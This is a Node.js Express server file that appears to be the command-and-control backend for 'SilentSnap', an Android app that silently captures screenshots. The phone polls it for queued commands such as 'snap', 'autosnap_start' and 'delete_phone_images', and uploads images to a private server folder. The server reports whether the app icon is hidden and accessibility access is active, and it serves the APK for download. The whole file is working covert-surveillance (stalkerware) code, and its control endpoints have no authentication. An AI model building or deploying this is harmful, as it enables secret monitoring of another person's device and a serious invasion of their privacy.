const express = require('express');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Dedicated private storage directory on server
const STORAGE_DIR = path.join(__dirname, 'private_storage');
if (!fs.existsSync(STORAGE_DIR)) {
  fs.mkdirSync(STORAGE_DIR, { recursive: true });
}

app.use(cors());
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));

// Serve static assets from public/ directory
app.use(express.static(path.join(__dirname, 'public')));

// In-memory state
let pendingCommand = null;
let lastSeen = null;
let latestDeviceStatus = {
  online: false,
  accessibilityActive: false,
  isAutoSnapRunning: false,
  autoSnapCount: 0,
  isAppIconHidden: false,
  isBatteryOptimizationIgnored: false,
  phonePrivateImagesCount: 0,
  lastSavedScreenshot: 'None',
  deviceTime: 'Never'
};
let latestScreenshotBytes = null;

// Phone Polling Endpoint (SilentSnap phone calls this periodically from 4G/5G/Wi-Fi)
app.post('/api/phone/poll', (req, res) => {
  lastSeen = Date.now();
  if (req.body) {
    latestDeviceStatus = {
      ...latestDeviceStatus,
      ...req.body,
      online: true,
      lastSeen: new Date().toISOString()
    };
  }

  // Deliver queued command if any
  const commandToSend = pendingCommand || 'none';
  pendingCommand = null; // Clear command once sent

  res.json({
    success: true,
    command: commandToSend,
    serverTime: new Date().toISOString()
  });
});

// Phone Upload Endpoint (Phone sends screenshot image)
app.post('/api/phone/upload', (req, res) => {
  lastSeen = Date.now();
  const { imageBase64, filename, path: savedPath } = req.body;

  if (imageBase64) {
    const fname = filename || `snap_${Date.now()}.png`;
    const filePath = path.join(STORAGE_DIR, fname);
    const buf = Buffer.from(imageBase64, 'base64');
    fs.writeFileSync(filePath, buf);

    latestScreenshotBytes = buf;
    latestDeviceStatus.lastSavedScreenshot = fname;
    console.log(`[SilentSnap] Saved screenshot to private folder: ${fname} (${buf.length} bytes)`);
  }

  res.json({ success: true, message: 'Screenshot uploaded and stored in private folder' });
});

// Admin Command Trigger (Dashboard or external curl triggers actions)
app.post('/api/cmd/:action', (req, res) => {
  const { action } = req.params;
  const validActions = [
    'snap',
    'refresh',
    'autosnap_start',
    'autosnap_stop',
    'sync_all',
    'delete_phone_images'
  ];

  if (!validActions.includes(action)) {
    return res.status(400).json({ success: false, error: 'Invalid command action' });
  }

  pendingCommand = action;
  console.log(`[SilentSnap] Queued command: ${action}`);
  res.json({ success: true, message: `Command '${action}' queued for phone`, pendingCommand });
});

// Status Endpoint
app.get('/api/status', (req, res) => {
  const isOnline = lastSeen && (Date.now() - lastSeen < 60000);
  const serverFilesCount = fs.existsSync(STORAGE_DIR)
    ? fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png')).length
    : 0;

  res.json({
    ...latestDeviceStatus,
    online: Boolean(isOnline),
    secondsSinceLastSeen: lastSeen ? Math.round((Date.now() - lastSeen) / 1000) : null,
    serverStorageImagesCount: serverFilesCount,
    hasScreenshot: Boolean(latestScreenshotBytes) || serverFilesCount > 0
  });
});

// List All Stored Private Images
app.get('/api/images', (req, res) => {
  try {
    const files = fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png'));
    const list = files.map(f => {
      const stat = fs.statSync(path.join(STORAGE_DIR, f));
      return {
        filename: f,
        url: `/api/image/${encodeURIComponent(f)}`,
        size: (stat.size / 1024).toFixed(1) + ' KB',
        time: stat.mtime.toLocaleString(),
        timestamp: stat.mtimeMs
      };
    }).sort((a, b) => b.timestamp - a.timestamp);

    res.json({ success: true, count: list.length, images: list });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Serve Specific Image
app.get('/api/image/:filename', (req, res) => {
  const safeFilename = path.basename(req.params.filename);
  const filePath = path.join(STORAGE_DIR, safeFilename);

  if (fs.existsSync(filePath)) {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-cache');
    res.sendFile(filePath);
  } else {
    res.status(404).json({ error: 'Image not found in private storage' });
  }
});

// Delete Specific Image
app.delete('/api/image/:filename', (req, res) => {
  const safeFilename = path.basename(req.params.filename);
  const filePath = path.join(STORAGE_DIR, safeFilename);

  if (fs.existsSync(filePath)) {
    fs.unlinkSync(filePath);
    console.log(`[SilentSnap] Deleted private image: ${safeFilename}`);
    res.json({ success: true, message: `Image '${safeFilename}' deleted successfully` });
  } else {
    res.status(404).json({ error: 'Image not found' });
  }
});

// Delete All Images on Server
app.delete('/api/images/all', (req, res) => {
  try {
    const files = fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png'));
    files.forEach(f => fs.unlinkSync(path.join(STORAGE_DIR, f)));
    latestScreenshotBytes = null;
    console.log(`[SilentSnap] Deleted all ${files.length} private images on server`);
    res.json({ success: true, message: `Deleted ${files.length} images from private server storage` });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Latest Screenshot Image Endpoint
app.get('/api/screenshot/latest', (req, res) => {
  if (latestScreenshotBytes) {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
    return res.send(latestScreenshotBytes);
  }

  // Fallback to most recent file in private storage
  const files = fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png'));
  if (files.length > 0) {
    const latestFile = files
      .map(f => ({ name: f, time: fs.statSync(path.join(STORAGE_DIR, f)).mtimeMs }))
      .sort((a, b) => b.time - a.time)[0].name;

    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
    return res.sendFile(path.join(STORAGE_DIR, latestFile));
  }

  res.status(404).json({ error: 'No screenshot uploaded yet' });
});

// Direct APK Download Endpoint
app.get('/download/apk', (req, res) => {
  const apkPath = path.resolve(__dirname, '..', 'SilentSnap-Standalone-Release.apk');
  if (fs.existsSync(apkPath)) {
    res.setHeader('Content-Disposition', 'attachment; filename="SilentSnap-Standalone-Release.apk"');
    res.setHeader('Content-Type', 'application/vnd.android.package-archive');
    return res.sendFile(apkPath);
  }
  res.status(404).send('APK not found. Please build release APK first.');
});

// Web Dashboard Interface (serves clean public/index.html)
app.get('/', (req, res) => {
  res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
  res.setHeader('Pragma', 'no-cache');
  res.setHeader('Expires', '0');
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.listen(PORT, () => {
  console.log(`================================================`);
  console.log(`🚀 SilentSnap Node.js Backend is running!`);
  console.log(`🌐 Web Dashboard: http://localhost:${PORT}`);
  console.log(`📁 Private Storage: ${STORAGE_DIR}`);
  console.log(`📱 Phone Poll Endpoint: http://localhost:${PORT}/api/phone/poll`);
  console.log(`================================================`);
});
